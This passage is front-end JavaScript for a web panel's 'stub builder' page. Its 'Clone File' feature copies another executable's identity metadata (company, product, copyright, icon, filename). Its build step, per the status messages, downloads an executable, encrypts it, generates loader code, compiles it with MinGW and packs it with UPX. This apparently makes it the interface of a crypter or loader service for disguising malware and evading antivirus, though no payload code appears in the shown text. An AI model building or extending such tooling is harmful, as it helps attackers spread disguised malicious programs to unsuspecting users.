             $('#iconPreview').html(`<img src="${url}" class="w-full h-full object-contain">`);
        } else {
             $('#iconPreview').html('<i class="lni lni-image text-gray-600 text-2xl"></i>');
        }
    });
    
    // Clone File functionality
    $('#cloneFileBtn').click(function() {
        console.log('Clone File Button Clicked');
        $('#cloneFileInput').click();
    });
    
    $('#cloneFileInput').change(function() {
        console.log('File Input Changed');
        const file = this.files[0];
        if (!file) {
            return;
        }
        
        const formData = new FormData();
        formData.append('exe_file', file);
        
        // Show loading state
        $('#cloneFileBtn').html('<i class="lni lni-spinner lni-is-spinning mr-2"></i> Extracting...').prop('disabled', true);
        
        $.ajax({
            url: '/basicauth/api/clone-assembly.php',
            method: 'POST',
            data: formData,
            processData: false,
            contentType: false,
            dataType: 'json',
            success: function(response) {
                if (response.success) {
                    console.log('Extracted Assembly Information:', response.data);
                    
                    if (response.data.icon_url) {
                        $('input[name="icon_url"]').val(response.data.icon_url).trigger('input');
                    }
                    
                    // Populate fields
                    $('input[name="file_desc"]').val(response.data.file_description);
                    $('input[name="prod_name"]').val(response.data.product_name);
                    $('input[name="comp_name"]').val(response.data.company_name);
                    $('input[name="copyright"]').val(response.data.copyright);
                    $('input[name="trademark"]').val(response.data.trademark);
                    $('input[name="orig_filename"]').val(response.data.original_filename);
                    
                    Swal.fire({
                        title: 'Success',
                        text: 'Assembly information cloned successfully! Saving configuration...',
                        icon: 'success',
                        timer: 1500,
                        showConfirmButton: false
                    }).then(() => {
                        // Auto-save
                        if (!$('input[name="save_config"]').length) {
                            $('form').append('<input type="hidden" name="save_config" value="1">');
                        }
                        $('form').submit();
                    });
                } else {
                    Swal.fire({
                        title: 'Error',
                        text: response.message || 'Failed to extract assembly info',
                        icon: 'error',
                        buttonsStyling: false,
                        confirmButtonText: 'OK',
                        customClass: {
                            confirmButton: 'text-white bg-blue-600 hover:bg-blue-700 focus:ring-4 focus:ring-blue-800 font-medium rounded-lg text-sm px-5 py-2.5 mr-2 mb-2 focus:outline-none'
                        }
                    });
                }
            },
            error: function(jqXHR, textStatus, errorThrown) {
                console.error('AJAX Error:', textStatus, errorThrown);
                Swal.fire({
                    title: 'Error',
                    text: 'Failed to upload file: ' + (jqXHR.responseText || textStatus),
                    icon: 'error',
                    buttonsStyling: false,
                    confirmButtonText: 'OK',
                    customClass: {
                        confirmButton: 'text-white bg-blue-600 hover:bg-blue-700 focus:ring-4 focus:ring-blue-800 font-medium rounded-lg text-sm px-5 py-2.5 mr-2 mb-2 focus:outline-none'
                    }
                });
            },
            complete: function() {
                // Reset button
                $('#cloneFileBtn').html('<i class="lni lni-files mr-2"></i> Clone File').prop('disabled', false);
            }
        });
    });

    // Build Stub functionality
    $('#buildStubBtn').click(function(e) {
        e.preventDefault();
        console.log('Build Stub Button Clicked');
        
        // Confirmation before building
        Swal.fire({
            title: 'Build Stub?',
            text: "This will compile a new stub with your current configuration. This process typically takes 15-30 seconds.",
            icon: 'question',
            showCancelButton: true,
            confirmButtonText: 'Yes, build it!',
            cancelButtonText: 'Cancel',
            buttonsStyling: false,
            customClass: {
                confirmButton: 'text-white bg-blue-600 hover:bg-blue-700 focus:ring-4 focus:ring-blue-800 font-medium rounded-lg text-sm px-5 py-2.5 mr-2 mb-2 focus:outline-none',
                cancelButton: 'text-white bg-red-600 hover:bg-red-700 focus:ring-4 focus:ring-red-800 font-medium rounded-lg text-sm px-5 py-2.5 mr-2 mb-2 focus:outline-none'
            }
        }).then((result) => {
            if (result.isConfirmed) {
                const buildBtn = $('#buildStubBtn');
                
                // Show the modal
                $('#buildStubModal').removeClass('hidden');
                $('#buildComplete').addClass('hidden');
                $('#buildStatus').html('<span class="inline-block animate-bounce">●</span> Initializing build...');
                $('#buildProgress').css('width', '0%');
                
                // Disable button
                buildBtn.prop('disabled', true).addClass('opacity-50 cursor-not-allowed').html('<i class="lni lni-spinner lni-is-spinning mr-2"></i>Building...');
                
                let isBuilding = true;
                let buildCompleted = false;
                let buildFilename = '';
                let buildBlob = null;
                
                // Play audio
                const audio = document.getElementById('buildAudio');
                if (audio) {
                    audio.volume = 0.5;
                    audio.play().catch(error => {
                        console.warn('Audio autoplay prevented:', error);
                        // Retry once interaction happens
                        setTimeout(() => {
                            if (isBuilding) {
                                audio.play().catch(e => console.warn('Audio play retry failed:', e));
                            }
                        }, 1000);
                    });
                }
                
                // Update status messages
                const statusMessages = [
                    'Fetching latest exe URL...',
                    'Downloading executable...',
                    'Encrypting data...',
                    'Generating loader code...',
                    'Compiling with MinGW...',
                    'Compressing with UPX...',
                    'Finalizing...'
                ];
                
                let currentStatus = 0;
                const totalSteps = statusMessages.length;
                
                const statusInterval = setInterval(function() {
                    if (currentStatus < statusMessages.length) {
                        const progress = ((currentStatus + 1) / totalSteps) * 100;
                        $('#buildStatus').html('<span class="inline-block animate-bounce">●</span> ' + statusMessages[currentStatus]);
                        $('#buildProgress').css('width', progress + '%');
                        currentStatus++;
                    }
                }, 2000);
                
                // Create form data
                const formData = new FormData();
                formData.append('dlstub', '1');
                
                // Fetch request
                fetch(window.location.href, {
                    method: 'POST',
                    body: formData
                })
                .then(response => {
                    if (!response.ok) throw new Error('Network response was not ok: ' + response.status);
                    return response.json();
                })
                .then((json) => {
                    if (json.error) throw new Error(json.error);
                    
                    clearInterval(statusInterval);
                    console.log('Build completed, received URL:', json.url);
                    
                    buildCompleted = true;
                    
                    const downloadUrl = window.location.href.split('?')[0] + '?page=stub-builder&download_proxy=' + encodeURIComponent(json.url) + '&filename=' + encodeURIComponent(json.filename);
                    const filename = json.filename;

                    $('#buildProgress').css('width', '100%');
                    $('#buildStatus').html('<span class="inline-block">✓</span> Build Complete!');
                    
                    // Stop audio
                    if (audio) {
                        audio.pause();
                        audio.currentTime = 0;
                    }
                    
                    isBuilding = false;
                    $('#buildStubBtn').prop('disabled', false).removeClass('opacity-50 cursor-not-allowed').html('<i class="lni lni-code mr-2"></i>Build Stub');
                    
                    $('#buildComplete').removeClass('hidden');
                    $('#buildComplete a').attr('href', downloadUrl).attr('download', filename);

                    // Start download
                    setTimeout(() => {
                        const a = document.createElement('a');
                        a.href = downloadUrl;
                        a.download = filename; 
                        document.body.appendChild(a);
                        a.click();
                        document.body.removeChild(a);
                        
                        setTimeout(function() {
                            $('#buildStubModal').addClass('hidden');
                        }, 3000);
                    }, 1000);
                })
                .catch(error => {
                    console.log('Request failed, attempting polling. Error:', error.message);
                    $('#buildStatus').html('<span class="inline-block animate-bounce">●</span> Finalizing (Polling)...');
                    
                    let pollAttempts = 0;
                    const maxPollAttempts = 30;
                    
                    const pollInterval = setInterval(() => {
                        pollAttempts++;
                        if (pollAttempts > maxPollAttempts) {
                            clearInterval(pollInterval);
                            clearInterval(statusInterval);
                            
                            if (audio) {
                                audio.pause();
                                audio.currentTime = 0;
                            }
                            
                            isBuilding = false;
                            $('#buildStubBtn').prop('disabled', false).removeClass('opacity-50 cursor-not-allowed').html('<i class="lni lni-code mr-2"></i>Build Stub');
                            $('#buildStubModal').addClass('hidden');
                            
                            Swal.fire({
                                icon: 'error',
                                title: 'Build Failed',
                                text: 'The build process timed out or failed. Please try again or check logs.',
                                buttonsStyling: false,
                                confirmButtonText: 'OK',
                                customClass: {
                                    confirmButton: 'text-white bg-blue-600 hover:bg-blue-700 focus:ring-4 focus:ring-blue-800 font-medium rounded-lg text-sm px-5 py-2.5 mr-2 mb-2 focus:outline-none'
                                }
                            });
                        }
                        
                        fetch(window.location.href + '&check_build_status=1')
                            .then(res => res.json())
                            .then(data => {
                                if (data.status === 'found') {
                                    clearInterval(pollInterval);
                                    clearInterval(statusInterval);
                                    
                                    if (audio) {
                                        audio.pause();
                                        audio.currentTime = 0;
                                    }
                                    
                                    $('#buildProgress').css('width', '100%');
                                    $('#buildStatus').html('<span class="inline-block">✓</span> Build Complete!');
                                    $('#buildComplete').removeClass('hidden');
                                    
                                    const downloadUrl = window.location.href.split('?')[0] + '?page=stub-builder&download_proxy=' + encodeURIComponent(data.url) + '&filename=' + encodeURIComponent(data.filename);
                                    
                                    $('#buildComplete a').attr('href', downloadUrl).attr('download', data.filename);
                                    
                                    isBuilding = false;
                                    $('#buildStubBtn').prop('disabled', false).removeClass('opacity-50 cursor-not-allowed').html('<i class="lni lni-code mr-2"></i>Build Stub');
                                    
                                    setTimeout(() => {
                                        const a = document.createElement('a');
                                        a.href = downloadUrl;
                                        a.download = data.filename;
                                        document.body.appendChild(a);
                                        a.click();
                                        document.body.removeChild(a);
                                        
                                        setTimeout(() => {
                                            $('#buildStubModal').addClass('hidden');
                                        }, 3000);
                                    }, 1000);
                                }
                            })
                            .catch(e => console.error('Polling error:', e));
                    }, 3000);
                });
            }
        });
    });
});
</script>
